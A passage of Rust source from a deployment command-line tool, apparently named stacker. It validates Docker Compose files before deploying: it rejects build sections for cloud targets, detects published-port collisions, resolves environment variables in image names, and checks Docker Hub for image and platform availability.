    let Some(serde_yaml::Value::Mapping(services)) = root.get(&services_key) else {
        return Ok(Vec::new());
    };

    Ok(services
        .iter()
        .filter_map(|(name, value)| {
            let serde_yaml::Value::Mapping(service) = value else {
                return None;
            };
            service.get(&build_key)?;
            Some(ComposeBuildService {
                name: name.as_str().unwrap_or("<unknown>").to_string(),
                image: service
                    .get(&image_key)
                    .and_then(|v| v.as_str())
                    .map(str::to_string),
            })
        })
        .collect())
}

/// Stop a cloud deploy that would ship a `build:` section.
///
/// A cloud deploy uploads only the compose file, the env file and bind-mounted
/// config files — [`crate::cli::config_bundle::build_config_bundle`] never
/// collects a Dockerfile or a build context. `docker compose up` on the remote
/// host therefore dies with `resolve : lstat <path>: no such file or directory`,
/// and only after the whole Ansible play has run. Failing here happens before a
/// server is provisioned.
///
/// `local` and `server` are untouched: a local deploy builds on this machine,
/// and a server deploy rsyncs the whole project directory before running
/// `docker compose up -d --build` (see `cli::install_runner`), so the build
/// context is present there.
fn reject_build_sections_for_cloud(
    compose_path: &Path,
    deploy_target: DeployTarget,
    compose_is_user_supplied: bool,
    project_name: &str,
) -> Result<(), CliError> {
    if deploy_target != DeployTarget::Cloud {
        return Ok(());
    }

    let building = collect_compose_build_services(compose_path)?;
    if building.is_empty() {
        return Ok(());
    }

    let names = building
        .iter()
        .map(|svc| format!("'{}'", svc.name))
        .collect::<Vec<_>>()
        .join(", ");
    let placeholder = format!(
        "your-org/{}:1.0.0",
        crate::helpers::stacker_labels::sanitize_service_code(project_name)
    );
    // The snippets below quote a real service from this compose, not a generic
    // `app:` — a user staring at a service named `api` should not have to
    // translate the example before applying it.
    let sample = &building[0];

    let mut message = format!(
        "cloud deploy cannot build images\n\n\
         {} declares 'build:' for service(s) {}.\n\
         A cloud deploy uploads only the compose file, the env file and bind-mounted\n\
         configs — the build context and Dockerfile never reach the server, so\n\
         'docker compose up' fails there with:\n\n\
         \x20   resolve : lstat <project>/.stacker: no such file or directory\n\n",
        compose_path.display(),
        names,
    );

    if let Some(image) = building.iter().find_map(|svc| svc.image.as_ref()) {
        let with_image = building
            .iter()
            .find(|svc| svc.image.is_some())
            .expect("image was just found");
        message.push_str(&format!(
            "Service '{}' already references image '{}', so drop its 'build:' section\n\
             and the image is pulled instead of built:\n\n\
             \x20   {}:\n\
             \x20     image: {}\n\
             \x20-    build:\n\
             \x20-      context: ...\n\n",
            with_image.name, image, with_image.name, image,
        ));
    } else if compose_is_user_supplied {
        message.push_str(&format!(
            "Replace the build with a published image:\n\n\
             \x20   {}:\n\
             \x20-    build:\n\
             \x20-      context: ...\n\
             \x20+    image: {placeholder}\n\n\
             Then:  docker push {placeholder}\n\
             \x20      stacker deploy --target cloud\n\n",
            sample.name,
        ));
    } else {
        // The compose was generated from stacker.yml, so `build:` is a symptom of
        // a missing `app.image` there. Pointing at the generated file would send
        // the user looking for a `build:` they never wrote.
        message.push_str(&format!(
            "This compose was generated from stacker.yml because app.image is not set.\n\
             Publish an image and reference it there:\n\n\
             \x20   app:\n\
             \x20+    image: {placeholder}\n\n\
             Then:  docker push {placeholder}\n\
             \x20      stacker deploy --target cloud --force-rebuild\n\n",
        ));
    }

    message.push_str(
        "Or build and run it on this machine instead:\n\
         \x20      stacker deploy --target local\n\
         \n\
         Remote targets — cloud and server alike — pull a pre-built image and\n\
         never build from source.",
    );

    Err(CliError::ConfigValidation(message))
}

/// Whether the generated compose predates the config it was generated from.
///
/// `.stacker/docker-compose.yml` is derived data, but it is reused whenever it
/// exists and `--force-rebuild` was not passed. If `stacker.yml` changed since
/// (an `app.image` added, a service renamed), the deploy ships an artifact that
/// contradicts the config — and on a cloud deploy that means shipping a `build:`
/// the user has already replaced with an image.
///
/// Conservative by design: any unreadable timestamp answers "not stale", so a
/// platform without mtimes keeps the previous reuse behaviour.
fn generated_compose_is_stale(config_path: &Path, compose_path: &Path) -> bool {
    let modified = |path: &Path| std::fs::metadata(path).and_then(|m| m.modified()).ok();
    match (modified(config_path), modified(compose_path)) {
        (Some(config_mtime), Some(compose_mtime)) => config_mtime > compose_mtime,
        _ => false,
    }
}

fn validate_compose_for_deploy(compose_path: &Path) -> Result<(), CliError> {
    let raw = std::fs::read_to_string(compose_path)?;
    let doc: serde_yaml::Value = serde_yaml::from_str(&raw)
        .map_err(|e| CliError::ConfigValidation(format!("Failed to parse compose file: {e}")))?;

    let root = match doc {
        serde_yaml::Value::Mapping(m) => m,
        _ => {
            return Err(CliError::ConfigValidation(
                "Compose file must be a YAML mapping at the top level".to_string(),
            ))
        }
    };

    let services_key = serde_yaml::Value::String("services".to_string());
    let include_key = serde_yaml::Value::String("include".to_string());
    let services = match root.get(&services_key) {
        Some(serde_yaml::Value::Mapping(m)) => Some(m),
        _ => None,
    };

    if services.is_none() {
        match root.get(&include_key) {
            Some(serde_yaml::Value::Sequence(_)) | Some(serde_yaml::Value::String(_)) => {
                return Ok(());
            }
            _ => {
                return Err(CliError::ConfigValidation(
                    "Compose file must define a top-level services mapping".to_string(),
                ))
            }
        }
    }

    let services = services.expect("services checked above");

    let mut published_ports: std::collections::BTreeMap<String, Vec<String>> =
        std::collections::BTreeMap::new();

    for (service_key, service_value) in services {
        let service_name = service_key.as_str().unwrap_or("<unknown>").to_string();
        let service_map = match service_value {
            serde_yaml::Value::Mapping(m) => m,
            _ => continue,
        };

        let ports_key = serde_yaml::Value::String("ports".to_string());
        let Some(serde_yaml::Value::Sequence(ports)) = service_map.get(&ports_key) else {
            continue;
        };

        for port in ports {
            if let Some(host_port) = extract_published_host_port(port) {
                published_ports
                    .entry(host_port)
                    .or_default()
                    .push(service_name.clone());
            }
        }
    }

    let collisions: Vec<String> = published_ports
        .into_iter()
        .filter_map(|(port, services)| {
            if services.len() > 1 {
                Some(format!(
                    "port {} is published by {}",
                    port,
                    services.join(", ")
                ))
            } else {
                None
            }
        })
        .collect();

    if collisions.is_empty() {
        Ok(())
    } else {
        Err(CliError::ConfigValidation(format!(
            "Compose file has conflicting published host ports: {}",
            collisions.join("; ")
        )))
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct ComposeImageRef {
    image: String,
    service_name: String,
    source_path: PathBuf,
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct DockerHubImageTarget {
    original: String,
    namespace: Option<String>,
    repository: String,
    tag: String,
}

impl DockerHubImageTarget {
    fn display_name(&self) -> String {
        match &self.namespace {
            Some(namespace) => format!("docker.io/{}/{}:{}", namespace, self.repository, self.tag),
            None => format!("docker.io/library/{}:{}", self.repository, self.tag),
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct RequiredImagePlatform {
    os: String,
    architecture: String,
}

impl RequiredImagePlatform {
    fn linux_amd64() -> Self {
        Self {
            os: "linux".to_string(),
            architecture: "amd64".to_string(),
        }
    }

    fn display_name(&self) -> String {
        format!("{}/{}", self.os, self.architecture)
    }

    fn matches(&self, image: &DockerHubTagImage) -> bool {
        image
            .os
            .as_deref()
            .map(|os| os.eq_ignore_ascii_case(&self.os))
            .unwrap_or(false)
            && image
                .architecture
                .as_deref()
                .map(|architecture| architecture.eq_ignore_ascii_case(&self.architecture))
                .unwrap_or(false)
    }
}

fn required_image_platform_for_deploy_target(
    deploy_target: &DeployTarget,
) -> Option<RequiredImagePlatform> {
    match deploy_target {
        DeployTarget::Cloud | DeployTarget::Server => Some(RequiredImagePlatform::linux_amd64()),
        DeployTarget::Local => None,
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
enum DockerHubImageCheckResult {
    Available,
    Missing,
    MissingPlatform {
        required: RequiredImagePlatform,
        available: Vec<String>,
    },
}

#[derive(Debug, serde::Deserialize)]
struct DockerHubTagDetails {
    #[serde(default)]
    images: Vec<DockerHubTagImage>,
}

#[derive(Debug, serde::Deserialize)]
struct DockerHubTagImage {
    architecture: Option<String>,
    os: Option<String>,
}

fn available_docker_hub_platforms(images: &[DockerHubTagImage]) -> Vec<String> {
    let mut platforms = std::collections::BTreeSet::new();

    for image in images {
        let Some(os) = image.os.as_deref() else {
            continue;
        };
        let Some(architecture) = image.architecture.as_deref() else {
            continue;
        };
        let os = os.trim();
        let architecture = architecture.trim();
        if os.is_empty() || architecture.is_empty() {
            continue;
        }
        platforms.insert(format!("{}/{}", os, architecture));
    }

    platforms.into_iter().collect()
}
fn validate_compose_images_for_deploy(
    compose_path: &Path,
    registry: Option<&RegistryConfig>,
    image_env: &std::collections::BTreeMap<String, String>,
    required_platform: Option<&RequiredImagePlatform>,
) -> Result<(), CliError> {
    let rt = tokio::runtime::Builder::new_current_thread()
        .enable_all()
        .build()
        .map_err(|e| {
            CliError::ConfigValidation(format!("Failed to create async runtime: {}", e))
        })?;

    validate_compose_images_for_deploy_with_checker(
        compose_path,
        image_env,
        required_platform,
        |target| {
            rt.block_on(check_docker_hub_image_exists(
                target,
                registry,
                required_platform,
            ))
        },
    )
}

fn validate_compose_images_for_deploy_with_checker<F>(
    compose_path: &Path,
    image_env: &std::collections::BTreeMap<String, String>,
    required_platform: Option<&RequiredImagePlatform>,
    mut checker: F,
) -> Result<(), CliError>
where
    F: FnMut(&DockerHubImageTarget) -> Result<DockerHubImageCheckResult, String>,
{
    let images = collect_compose_image_refs(compose_path)?;
    let mut problems = Vec::new();

    for image_ref in images {
        let resolved_image =
            resolve_compose_image_reference(&image_ref.image, image_env).map_err(|err| {
                CliError::ConfigValidation(format!(
                    "Failed to resolve image for service '{}' in {}: {}",
                    image_ref.service_name,
                    image_ref.source_path.display(),
                    err
                ))
            })?;

        let Some(target) = parse_docker_hub_image_target(&resolved_image) else {
            continue;
        };

        match checker(&target) {
            Ok(DockerHubImageCheckResult::Available) => {}
            Ok(DockerHubImageCheckResult::Missing) => problems.push(format!(
                "{} (service '{}' in {})",
                target.display_name(),
                image_ref.service_name,
                image_ref.source_path.display()
            )),
            Ok(DockerHubImageCheckResult::MissingPlatform {
                required,
                available,
            }) => {
                let available_suffix = if available.is_empty() {
                    String::new()
                } else {
                    format!("; available platforms: {}", available.join(", "))
                };
                problems.push(format!(
                    "{} (service '{}' in {}) does not publish required platform {}{}",
                    target.display_name(),
                    image_ref.service_name,
                    image_ref.source_path.display(),
                    required.display_name(),
                    available_suffix
                ));
            }
            Err(err) => eprintln!(
                "  Warning: could not verify image {} before deploy: {}",
                target.display_name(),
                err
            ),
        }
    }

    if problems.is_empty() {
        Ok(())
    } else if let Some(required_platform) = required_platform {
        Err(CliError::ConfigValidation(format!(
            "Compose image preflight failed. These images are missing, inaccessible, or incompatible with required platform {}: {}",
            required_platform.display_name(),
            problems.join("; ")
        )))
    } else {
        Err(CliError::ConfigValidation(format!(
            "Compose image preflight failed. These images are missing or inaccessible: {}",
            problems.join("; ")
        )))
    }
}

fn print_registry_auth_guidance_if_needed(
    compose_path: &Path,
    config: &StackerConfig,
    image_env: &std::collections::BTreeMap<String, String>,
) -> Result<(), CliError> {
    let registry_creds = resolve_docker_registry_credentials(config);
    if registry_creds.contains_key("docker_username")
        && registry_creds.contains_key("docker_password")
    {
        return Ok(());
    }

    let images = collect_registry_auth_candidate_images(compose_path, image_env)?;
    if images.is_empty() {
        return Ok(());
    }

    eprintln!("  Registry auth: no deploy registry credentials were resolved.");
    eprintln!(
        "    If these images are private, set STACKER_DOCKER_USERNAME, STACKER_DOCKER_PASSWORD, and STACKER_DOCKER_REGISTRY, or configure deploy.registry."
    );
    eprintln!("    Candidate image(s): {}", images.join(", "));
    Ok(())
}

fn collect_registry_auth_candidate_images(
    compose_path: &Path,
    image_env: &std::collections::BTreeMap<String, String>,
) -> Result<Vec<String>, CliError> {
    let mut candidates = Vec::new();
    let mut seen = std::collections::BTreeSet::new();

    for image_ref in collect_compose_image_refs(compose_path)? {
        let resolved_image =
            resolve_compose_image_reference(&image_ref.image, image_env).map_err(|err| {
                CliError::ConfigValidation(format!(
                    "Failed to resolve image for service '{}' in {}: {}",
                    image_ref.service_name,
                    image_ref.source_path.display(),
                    err
                ))
            })?;
        if image_may_require_registry_auth(&resolved_image) && seen.insert(resolved_image.clone()) {
            candidates.push(resolved_image);
        }
    }

    Ok(candidates)
}

fn image_may_require_registry_auth(image: &str) -> bool {
    let image = image.trim();
    if image.is_empty() {
        return false;
    }

    let without_digest = image.split('@').next().unwrap_or(image);
    let (without_tag, _) = split_image_tag(without_digest);
    let parts: Vec<&str> = without_tag.split('/').collect();
    if parts.len() > 1 && is_registry_host(parts[0]) {
        return !is_docker_hub_host(parts[0]) || parts.len() > 2;
    }

    parts.len() == 2 && parts[0] != "library"
}

fn collect_compose_image_refs(compose_path: &Path) -> Result<Vec<ComposeImageRef>, CliError> {
    let mut visited = std::collections::BTreeSet::new();
    let mut images = Vec::new();
    collect_compose_image_refs_from_file(compose_path, &mut visited, &mut images)?;
    Ok(images)
}

fn collect_compose_image_refs_from_file(
    compose_path: &Path,
    visited: &mut std::collections::BTreeSet<PathBuf>,
    images: &mut Vec<ComposeImageRef>,
) -> Result<(), CliError> {
    let visited_key =
        std::fs::canonicalize(compose_path).unwrap_or_else(|_| compose_path.to_path_buf());
    if !visited.insert(visited_key) {
        return Ok(());
    }

    let raw = std::fs::read_to_string(compose_path)?;
    let doc: serde_yaml::Value = serde_yaml::from_str(&raw)
        .map_err(|e| CliError::ConfigValidation(format!("Failed to parse compose file: {e}")))?;

    let root = match doc {
        serde_yaml::Value::Mapping(m) => m,
        _ => {
            return Err(CliError::ConfigValidation(
                "Compose file must be a YAML mapping at the top level".to_string(),
            ))
        }
    };

    let services_key = serde_yaml::Value::String("services".to_string());
    let build_key = serde_yaml::Value::String("build".to_string());
    let image_key = serde_yaml::Value::String("image".to_string());

    if let Some(serde_yaml::Value::Mapping(services)) = root.get(&services_key) {
        for (service_key, service_value) in services {
            let service_name = service_key.as_str().unwrap_or("<unknown>").to_string();
            let service_map = match service_value {
                serde_yaml::Value::Mapping(m) => m,
                _ => continue,
            };

            if service_map.contains_key(&build_key) {
                continue;
            }

            let Some(image) = service_map.get(&image_key).and_then(|value| value.as_str()) else {
                continue;
            };

            images.push(ComposeImageRef {
                image: image.to_string(),
                service_name,
                source_path: compose_path.to_path_buf(),
            });
        }
    }

    for include_path in collect_compose_include_paths(&root, compose_path)? {
        if !include_path.exists() {
            return Err(CliError::ConfigValidation(format!(
                "Included compose file not found: {}",
                include_path.display()
            )));
        }
        collect_compose_image_refs_from_file(&include_path, visited, images)?;
    }

    Ok(())
}

fn collect_compose_include_paths(
    root: &serde_yaml::Mapping,
    compose_path: &Path,
) -> Result<Vec<PathBuf>, CliError> {
    let include_key = serde_yaml::Value::String("include".to_string());
    let Some(include_value) = root.get(&include_key) else {
        return Ok(Vec::new());
    };

    let compose_dir = compose_path.parent().unwrap_or_else(|| Path::new("."));
    let mut paths = Vec::new();
    append_compose_include_paths(include_value, compose_dir, &mut paths)?;
    Ok(paths)
}

fn append_compose_include_paths(
    value: &serde_yaml::Value,
    compose_dir: &Path,
    output: &mut Vec<PathBuf>,
) -> Result<(), CliError> {
    match value {
        serde_yaml::Value::String(path) => {
            let path = PathBuf::from(path);
            output.push(if path.is_absolute() {
                path
            } else {
                compose_dir.join(path)
            });
        }
        serde_yaml::Value::Sequence(entries) => {
            for entry in entries {
                append_compose_include_paths(entry, compose_dir, output)?;
            }
        }
        serde_yaml::Value::Mapping(map) => {
            let path_key = serde_yaml::Value::String("path".to_string());
            if let Some(path_value) = map.get(&path_key) {
                append_compose_include_paths(path_value, compose_dir, output)?;
            }
        }
        _ => {}
    }

    Ok(())
}

fn parse_docker_hub_image_target(image: &str) -> Option<DockerHubImageTarget> {
    let image = image.trim();
    if image.is_empty() {
        return None;
    }

    let without_digest = image.split('@').next().unwrap_or(image);
    let (without_tag, tag) = split_image_tag(without_digest);
    let parts: Vec<&str> = without_tag.split('/').collect();

    let remainder = if parts.len() > 1 && is_registry_host(parts[0]) {
        if !is_docker_hub_host(parts[0]) {
            return None;
        }
        &parts[1..]
    } else {
        &parts[..]
    };

    match remainder {
        [repo] => Some(DockerHubImageTarget {
            original: image.to_string(),
            namespace: None,
            repository: (*repo).to_string(),
            tag,
        }),
        [namespace, repo] if *namespace == "library" => Some(DockerHubImageTarget {
            original: image.to_string(),
            namespace: None,
            repository: (*repo).to_string(),
            tag,
        }),
        [namespace, repo] => Some(DockerHubImageTarget {
            original: image.to_string(),
            namespace: Some((*namespace).to_string()),
            repository: (*repo).to_string(),
            tag,
        }),
        _ => None,
    }
}

fn split_image_tag(image: &str) -> (&str, String) {
    if let Some(pos) = image.rfind(':') {
        let after_colon = &image[pos + 1..];
        if !after_colon.contains('/') {
            return (&image[..pos], after_colon.to_string());
        }
    }
    (image, "latest".to_string())
}

fn is_registry_host(segment: &str) -> bool {
    segment.contains('.') || segment.contains(':') || segment.eq_ignore_ascii_case("localhost")
}

fn is_docker_hub_host(segment: &str) -> bool {
    let lower = segment
        .trim()
        .trim_end_matches('/')
        .trim_start_matches("https://")
        .trim_start_matches("http://")
        .to_ascii_lowercase();
    lower == "docker.io"
        || lower == "hub.docker.com"
        || lower == "index.docker.io"
        || lower == "index.docker.io/v1"
        || lower == "registry-1.docker.io"
}

fn docker_hub_auth(registry: Option<&RegistryConfig>) -> Option<(&str, &str)> {
    let registry = registry?;
    let username = registry.username.as_deref()?.trim();
    let password = registry.password.as_deref()?.trim();

    if username.is_empty() || password.is_empty() {
        return None;
    }

    let uses_docker_hub = registry
        .server
        .as_deref()
        .map(is_docker_hub_host)
        .unwrap_or(true);
    if uses_docker_hub {
        Some((username, password))
    } else {
        None
    }
}

async fn check_docker_hub_image_exists(
    target: &DockerHubImageTarget,
    registry: Option<&RegistryConfig>,
    required_platform: Option<&RequiredImagePlatform>,
) -> Result<DockerHubImageCheckResult, String> {
    let client = reqwest::Client::new();
    let auth_token = if let Some((username, password)) = docker_hub_auth(registry) {
        Some(login_to_docker_hub(&client, username, password).await?)
    } else {
        None
    };

    let url = match &target.namespace {
        Some(namespace) => format!(
            "https://hub.docker.com/v2/namespaces/{}/repositories/{}/tags/{}",
            namespace, target.repository, target.tag
        ),
        None => format!(
            "https://hub.docker.com/v2/repositories/library/{}/tags/{}",
            target.repository, target.tag
        ),
    };

    let mut request = client.get(url).header("Accept", "application/json");
    if let Some(token) = auth_token {
        request = request.bearer_auth(token);
    }

    let response = request.send().await.map_err(|e| e.to_string())?;
    let status = response.status();
    if status.is_success() {
        if let Some(required_platform) = required_platform {
            let body: DockerHubTagDetails = response.json().await.map_err(|e| e.to_string())?;
            if !body.images.is_empty()
                && !body
                    .images
                    .iter()
                    .any(|image| required_platform.matches(image))
            {
                return Ok(DockerHubImageCheckResult::MissingPlatform {
                    required: required_platform.clone(),
                    available: available_docker_hub_platforms(&body.images),
                });
            }
        }

        Ok(DockerHubImageCheckResult::Available)
    } else if status == reqwest::StatusCode::NOT_FOUND
        || status == reqwest::StatusCode::UNAUTHORIZED
        || status == reqwest::StatusCode::FORBIDDEN
    {
        Ok(DockerHubImageCheckResult::Missing)
    } else {
        Err(format!("Docker Hub API returned {}", status))
    }
}

async fn login_to_docker_hub(
    client: &reqwest::Client,
    username: &str,
    password: &str,
) -> Result<String, String> {
    let response = client
        .post("https://hub.docker.com/v2/users/login")
        .json(&serde_json::json!({
            "username": username,
            "password": password,
        }))
        .send()
        .await
        .map_err(|e| e.to_string())?;

    if !response.status().is_success() {
        return Err(format!(
            "Docker Hub login failed with status {}",
            response.status()
        ));
    }

    let body: serde_json::Value = response.json().await.map_err(|e| e.to_string())?;
    body.get("token")
        .and_then(|value| value.as_str())
        .map(|token| token.to_string())
        .ok_or_else(|| "Docker Hub login response did not include a token".to_string())
}

fn build_image_env_lookup(
    project_dir: &Path,
    config: &StackerConfig,
) -> Result<std::collections::BTreeMap<String, String>, CliError> {
    let mut env_map = std::collections::BTreeMap::new();

    if let Some(env_file) = &config.env_file {
        let env_path = if env_file.is_absolute() {
            env_file.clone()
        } else {
            project_dir.join(env_file)
        };

        if env_path.exists() {
            let iter = dotenvy::from_path_iter(&env_path).map_err(|e| {
                CliError::ConfigValidation(format!(
                    "Failed to read env file {}: {}",
                    env_path.display(),
                    e
                ))
            })?;

            for item in iter {
                let (key, value) = item.map_err(|e| {
                    CliError::ConfigValidation(format!(
                        "Failed to parse env file {}: {}",
                        env_path.display(),
                        e
                    ))
                })?;
                env_map.insert(key, value);
            }
        }
    }

    for (key, value) in &config.env {
        env_map.insert(key.clone(), value.clone());
    }

    for (key, value) in std::env::vars() {
        env_map.insert(key, value);
    }

    Ok(env_map)
}

fn merge_compose_public_ports_into_app_config(
    config: &mut StackerConfig,
    compose_path: &Path,
    env_lookup: &std::collections::BTreeMap<String, String>,
) -> Result<(), CliError> {
    let compose_ports = extract_compose_public_port_specs(compose_path, env_lookup)?;
    if compose_ports.is_empty() {
        return Ok(());
    }

    let mut seen = std::collections::BTreeSet::new();
    let mut merged = Vec::new();

    for port in &config.app.ports {
        if seen.insert(port.clone()) {
            merged.push(port.clone());
        }
    }

    for port in compose_ports {
        if seen.insert(port.clone()) {
            merged.push(port);
        }
    }

    config.app.ports = merged;
    Ok(())
}

fn extract_compose_public_port_specs(
    compose_path: &Path,
    env_lookup: &std::collections::BTreeMap<String, String>,
) -> Result<Vec<String>, CliError> {
    let raw = std::fs::read_to_string(compose_path).map_err(|err| {
        CliError::ConfigValidation(format!(
            "Failed to read compose file {}: {}",
            compose_path.display(),
            err
        ))
    })?;
    let doc: serde_yaml::Value = serde_yaml::from_str(&raw).map_err(|err| {
        CliError::ConfigValidation(format!(
            "Failed to parse compose file {}: {}",
            compose_path.display(),
            err
        ))
    })?;

    let services = doc
        .as_mapping()
        .and_then(|root| root.get(serde_yaml::Value::String("services".to_string())))
        .and_then(serde_yaml::Value::as_mapping);

    let Some(services) = services else {
        return Ok(Vec::new());
    };

    let mut seen = std::collections::BTreeSet::new();
    let mut ports = Vec::new();

    for service_value in services.values() {
        let Some(service_map) = service_value.as_mapping() else {
            continue;
        };
        let Some(port_values) = service_map
            .get(serde_yaml::Value::String("ports".to_string()))
            .and_then(serde_yaml::Value::as_sequence)
        else {
            continue;
        };

        for port_value in port_values {
            if let Some(spec) = compose_public_port_spec(port_value, env_lookup) {
                if seen.insert(spec.clone()) {
                    ports.push(spec);
                }
            }
        }
    }

    Ok(ports)
}

fn compose_public_port_spec(
    port_value: &serde_yaml::Value,
    env_lookup: &std::collections::BTreeMap<String, String>,
) -> Option<String> {
    match port_value {
        serde_yaml::Value::String(spec) => short_compose_public_port_spec(spec, env_lookup),
        serde_yaml::Value::Mapping(mapping) => long_compose_public_port_spec(mapping, env_lookup),
        _ => None,
    }
}

fn long_compose_public_port_spec(
    mapping: &serde_yaml::Mapping,
    env_lookup: &std::collections::BTreeMap<String, String>,
) -> Option<String> {
    let host_ip = yaml_scalar_as_string(mapping, "host_ip")
        .map(|value| resolve_compose_port_env(&value, env_lookup));
    if host_ip
        .as_deref()
        .is_some_and(|value| !is_public_compose_host_ip(value))
    {
        return None;
    }

    let protocol = yaml_scalar_as_string(mapping, "protocol")
        .unwrap_or_else(|| "tcp".to_string())
        .to_ascii_lowercase();
    if protocol != "tcp" {
        return None;
    }

    let published = yaml_scalar_as_string(mapping, "published")
        .map(|value| resolve_compose_port_env(&value, env_lookup))?;
    let target = yaml_scalar_as_string(mapping, "target")
        .map(|value| resolve_compose_port_env(&value, env_lookup))?;

    format_compose_public_port_spec(&published, &target)
}

fn short_compose_public_port_spec(
    spec: &str,
    env_lookup: &std::collections::BTreeMap<String, String>,
) -> Option<String> {
    let resolved = resolve_compose_port_env(spec.trim(), env_lookup);
    let without_protocol = match resolved.rsplit_once('/') {
        Some((port_spec, protocol)) if protocol.eq_ignore_ascii_case("tcp") => port_spec,
        Some(_) => return None,
        None => resolved.as_str(),
    };

    let (host_ip, host_port, container_port) = split_short_compose_port_spec(without_protocol)?;
    if host_ip.is_some_and(|value| !is_public_compose_host_ip(&value)) {
        return None;
    }

    format_compose_public_port_spec(&host_port, &container_port)
}

fn split_short_compose_port_spec(spec: &str) -> Option<(Option<String>, String, String)> {
    let trimmed = spec.trim();
    if trimmed.is_empty() {
        return None;
    }

    let parts = split_compose_port_parts(trimmed);
    match parts.len() {
        0 | 1 => None,
        2 => Some((None, parts[0].clone(), parts[1].clone())),
        _ => {
            let host_ip = parts[..parts.len() - 2].join(":");
            Some((
                Some(host_ip),
                parts[parts.len() - 2].clone(),
                parts[parts.len() - 1].clone(),
            ))
        }
    }
}

fn split_compose_port_parts(spec: &str) -> Vec<String> {
    let trimmed = spec.trim();
    if let Some(rest) = trimmed.strip_prefix('[') {
        if let Some(closing) = rest.find(']') {
            let host_ip = &rest[..closing];
            let after_bracket = rest[closing + 1..].trim_start_matches(':');
            let mut parts = vec![host_ip.to_string()];
            parts.extend(after_bracket.split(':').map(ToOwned::to_owned));
            return parts;
        }
    }

    trimmed.split(':').map(ToOwned::to_owned).collect()
}

fn yaml_scalar_as_string(mapping: &serde_yaml::Mapping, key: &str) -> Option<String> {
    mapping
        .get(serde_yaml::Value::String(key.to_string()))
        .and_then(|value| match value {
            serde_yaml::Value::String(value) => Some(value.clone()),
            serde_yaml::Value::Number(value) => Some(value.to_string()),
            _ => None,
        })
}

fn format_compose_public_port_spec(host_port: &str, container_port: &str) -> Option<String> {
    let host_port = host_port.trim();
    let container_port = container_port.trim();

    if !is_valid_tcp_port(host_port) || !is_valid_tcp_port(container_port) {
        return None;
    }

    Some(format!("{}:{}", host_port, container_port))
}

fn is_valid_tcp_port(value: &str) -> bool {
    value
        .parse::<u16>()
        .is_ok_and(|port| (1..=65535).contains(&port))
}

fn is_public_compose_host_ip(value: &str) -> bool {
    let normalized = value
        .trim()
        .trim_matches('"')
        .trim_matches('\'')
        .trim_start_matches('[')
        .trim_end_matches(']');

    matches!(normalized, "" | "0.0.0.0" | "::" | "*")
}

fn resolve_compose_port_env(
    value: &str,
    env_lookup: &std::collections::BTreeMap<String, String>,
) -> String {
    let mut result = String::with_capacity(value.len());
    let mut rest = value;

    while let Some(start) = rest.find("${") {
        result.push_str(&rest[..start]);
        let after_start = &rest[start + 2..];
        let Some(end) = after_start.find('}') else {
            result.push_str(&rest[start..]);
            return result;
        };

        let expression = &after_start[..end];
        result.push_str(&resolve_compose_port_env_expression(expression, env_lookup));
        rest = &after_start[end + 1..];
    }

    result.push_str(rest);
    result
}

fn resolve_compose_port_env_expression(
    expression: &str,
    env_lookup: &std::collections::BTreeMap<String, String>,
) -> String {
    for separator in [":-", "-"] {
        if let Some((name, fallback)) = expression.split_once(separator) {
            return env_lookup
                .get(name)
                .filter(|value| !value.is_empty() || separator == "-")
                .cloned()
                .unwrap_or_else(|| fallback.to_string());
        }
    }

    env_lookup.get(expression).cloned().unwrap_or_default()
}

fn resolve_compose_image_reference(
    value: &str,
    vars: &std::collections::BTreeMap<String, String>,
) -> Result<String, String> {
    let mut output = String::new();
    let mut cursor = 0usize;

    while let Some(relative_start) = value[cursor..].find("${") {
        let start = cursor + relative_start;
        output.push_str(&value[cursor..start]);

        let expr_start = start + 2;
        let Some(relative_end) = value[expr_start..].find('}') else {
            return Err(format!("unterminated variable expression in '{}'", value));
        };
        let end = expr_start + relative_end;
        let expr = &value[expr_start..end];
        output.push_str(&resolve_compose_variable_expression(expr, vars)?);
        cursor = end + 1;
    }

    output.push_str(&value[cursor..]);
    let trimmed = output.trim();
    if trimmed.is_empty() {
        Err(format!(
            "image reference '{}' resolved to an empty value",
            value
        ))
    } else {
        Ok(trimmed.to_string())
    }
}

fn resolve_compose_variable_expression(
    expr: &str,
    vars: &std::collections::BTreeMap<String, String>,
) -> Result<String, String> {
    if let Some((name, fallback)) = expr.split_once(":-") {
        return match vars.get(name) {
            Some(value) if !value.is_empty() => Ok(value.clone()),
            _ => Ok(fallback.to_string()),
        };
    }

    if let Some((name, fallback)) = expr.split_once('-') {
        return match vars.get(name) {
            Some(value) => Ok(value.clone()),
            None => Ok(fallback.to_string()),
        };
    }

    if let Some((name, message)) = expr.split_once(":?") {
        return match vars.get(name) {
            Some(value) if !value.is_empty() => Ok(value.clone()),
            _ => Err(if message.is_empty() {
                format!("required variable {} is not set", name)
            } else {
                message.to_string()
            }),
        };
    }

    if let Some((name, message)) = expr.split_once('?') {
        return match vars.get(name) {
            Some(value) => Ok(value.clone()),
            None => Err(if message.is_empty() {
                format!("required variable {} is not set", name)
            } else {
                message.to_string()
            }),
        };
    }

    vars.get(expr)
        .cloned()
        .ok_or_else(|| format!("variable {} is not set", expr))
}

fn extract_published_host_port(port: &serde_yaml::Value) -> Option<String> {
    match port {
        serde_yaml::Value::String(spec) => extract_host_port_from_string(spec),
        serde_yaml::Value::Mapping(m) => {
            let published_key = serde_yaml::Value::String("published".to_string());
            m.get(&published_key).and_then(|value| match value {
                serde_yaml::Value::String(s) => Some(s.clone()),
                serde_yaml::Value::Number(n) => Some(n.to_string()),
                _ => None,
            })
        }
        _ => None,
    }
}

fn extract_host_port_from_string(spec: &str) -> Option<String> {
    let trimmed = spec.trim();
    if trimmed.is_empty() {
        return None;
    }

    let protocol = trimmed
        .rsplit_once('/')
        .map(|(_, proto)| proto.trim().to_lowercase());
    let without_protocol = trimmed.split('/').next().unwrap_or(trimmed);
    let parts: Vec<&str> = without_protocol.split(':').collect();

    if parts.len() < 2 {
        return None;
    }

    let mut result = parts
        .get(parts.len().saturating_sub(2))
        .map(|part| part.trim().to_string())
        .filter(|part| !part.is_empty())?;

    if let Some(proto) = protocol {
        result.push_str(&format!("/{}", proto));
    }

    Some(result)
}

/// Detect host-port collisions between stacker.yml `services:` and a user-supplied compose file.
///
/// `config_with_compose_secret_target_services` merges compose services into the config by name,
/// so two services with different names but the same host port will both survive the merge and
/// cause Docker to fail at runtime.  This check catches that case locally before any remote
